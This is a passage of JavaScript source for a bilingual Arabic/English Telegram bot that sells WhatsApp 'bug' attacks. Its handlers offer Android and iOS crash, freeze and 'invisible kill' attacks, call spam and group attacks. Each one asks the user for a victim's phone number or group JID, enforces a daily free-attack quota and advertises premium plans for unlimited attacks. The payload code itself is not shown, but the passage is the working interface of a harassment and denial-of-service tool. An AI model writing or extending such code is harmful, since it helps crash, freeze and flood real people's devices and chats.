                    : `<blockquote>⚠️ <b>لازم تربط رقمك الشخصي</b>\n\nيجب ربط رقم واتساب الشخصي الخاص بك قبل الهجوم على الجروبات.\n\nهذا مطلوب لحماية الأرقام المشتركة في هجمات الجروبات.</blockquote>`;
                await editOrReply(ctx, msg, { reply_markup: kb });
                return;
            }

            setState(userId, 'enter_xgroup_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>👥 <b>Group Bug Attack</b>\n\nSend the group JID.\nExample: <code>120363xxx@g.us</code></blockquote>`
                : `<blockquote>👥 <b>هجوم جروب</b>\n\nأرسل JID الجروب.\nمثال: <code>120363xxx@g.us</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        
        // ===== NEW ANDROID ATTACKS =====
        NOR.callbackQuery('do_crashandroid', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_crashandroid_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.android} <b>Android Crash</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.android} <b>Android Crash</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_androfreez', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_androfreez_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.android} <b>Android Freeze</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.android} <b>Android Freeze</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_xdroidinvisible', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_xdroidinvisible_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.android} <b>Android Invisible</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.android} <b>Android Invisible</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_xblackdelay', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_xblackdelay_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.android} <b>Black Delay</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.android} <b>Black Delay</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_betakill', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_betakill_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.android} <b>Beta Kill</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.android} <b>Beta Kill</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        // ===== NEW iOS ATTACKS =====
        NOR.callbackQuery('do_iosinvis', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_iosinvis_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.ios} <b>iOS Invisible</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.ios} <b>iOS Invisible</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_iosbrutality', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_iosbrutality_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.ios} <b>iOS Brutality</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.ios} <b>iOS Brutality</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_freezeios', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_freezeios_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.ios} <b>iOS Freeze</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.ios} <b>iOS Freeze</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_xsiphon', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_xsiphon_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.ios} <b>iOS Siphon</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.ios} <b>iOS Siphon</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_xpios', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_xpios_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.ios} <b>iOS Crash</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.ios} <b>iOS Crash</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_xxioss', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_xxioss_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.ios} <b>iOS Hidden</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.ios} <b>iOS Hidden</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_xinvisiblekill', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_xinvisiblekill_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.ios} <b>Invisible Kill</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.ios} <b>Invisible Kill</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        // ===== CRASH/KILL ATTACKS =====
        NOR.callbackQuery('do_crashkill', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_crashkill_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Crash</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>تعطيل</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_crashspam', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_crashspam_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Crash Spam</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>Crash Spam</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_brutality', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_brutality_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Brutality</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>Brutality</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_jammer', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_jammer_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Jammer</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>Jammer</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_foxdelay', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_foxdelay_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Fox Delay</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>Fox Delay</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_invisible', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_invisible_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Invisible</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>مخفي</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_msgdro', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_msgdro_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.fire} <b>Message Drop</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.fire} <b>Message Drop</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        // ===== CALL ATTACKS =====
        NOR.callbackQuery('do_callspam', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            setState(userId, 'enter_callspam_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.satellite} <b>Call Spam</b>\n\nSend the target phone number with country code.\nExample: <code>+92020065715</code></blockquote>`
                : `<blockquote>${CE.satellite} <b>سبام مكالمات</b>\n\nأرسل رقم الهدف مع رمز الدولة.\nمثال: <code>+92020065715</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        // ===== NEW GROUP ATTACKS =====
        NOR.callbackQuery('do_groupmix', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            const chatId = ctx.chat.id.toString();
            const hasPersonal = (waSessions[chatId] && waSessions[chatId].length > 0);
            if (!hasPersonal) {
                const kb = { inline_keyboard: [[
                    { text: lang === 'en' ? 'Pair Now' : 'اربط الآن', callback_data: 'wa_pair_new', style: 'success', icon_custom_emoji_id: BUTTON_CE.satellite },
                    { text: '🔙', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]]};
                const msg = lang === 'en'
                    ? `<blockquote>⚠️ <b>Personal Number Required</b>\n\nYou must link your personal WhatsApp number first.</blockquote>`
                    : `<blockquote>⚠️ <b>لازم تربط رقمك الشخصي</b>\n\nيجب ربط رقم واتساب الشخصي أولاً.</blockquote>`;
                await editOrReply(ctx, msg, { reply_markup: kb });
                return;
            }
            setState(userId, 'enter_groupmix_target');
            const kb = createCancelKeyboard(lang);
            const msg = lang === 'en'
                ? `<blockquote>${CE.people} <b>Group Mix</b>\n\nSend the group JID.\nExample: <code>120363xxx@g.us</code></blockquote>`
                : `<blockquote>${CE.people} <b>مكس جروب</b>\n\nأرسل JID الجروب.\nمثال: <code>120363xxx@g.us</code></blockquote>`;
            await editOrReply(ctx, msg, { reply_markup: kb });
        });

        NOR.callbackQuery('do_betagc', async (ctx) => {
            await ctx.answerCallbackQuery();
            const userId = ctx.from.id;
            const db = getDB();
            const lang = db.lang[userId] || 'ar';
            const attackCheck = canUserAttack(userId);
            if (!attackCheck.allowed) {
                const limitKb = createBackKeyboard('new_target', lang);
                const limitMsg = lang === 'en'
                    ? `<blockquote>🚫 <b>Daily Limit Reached</b>

You have used all your free attacks for today (${attackCheck.limit}).
⭐ Become premium for unlimited attacks, or invite friends to earn points!</blockquote>`
                    : `<blockquote>🚫 <b>وصلت للحد اليومي</b>

لقد استخدمت كل هجماتك المجانية اليوم (${attackCheck.limit}).
⭐ اشترك مميز لهجمات بلا حدود، أو ادعُ أصدقائك لتكسب نقاط!</blockquote>`;
                await editOrReply(ctx, limitMsg, { reply_markup: limitKb });
                return;
            }
            const chatId = ctx.chat.id.toString();
            const hasPersonal = (waSessions[chatId] && waSessions[chatId].length > 0);
            if (!hasPersonal) {
                const kb = { inline_keyboard: [[
                    { text: lang === 'en' ? 'Pair Now' : 'اربط الآن', callback_data: 'wa_pair_new', style: 'success', icon_custom_emoji_id: BUTTON_CE.satellite },
                    { text: '🔙', callback_data: 'new_target', style: 'danger', icon_custom_emoji_id: '5352759161945867747' }
                ]]};
                const msg = lang === 'en'
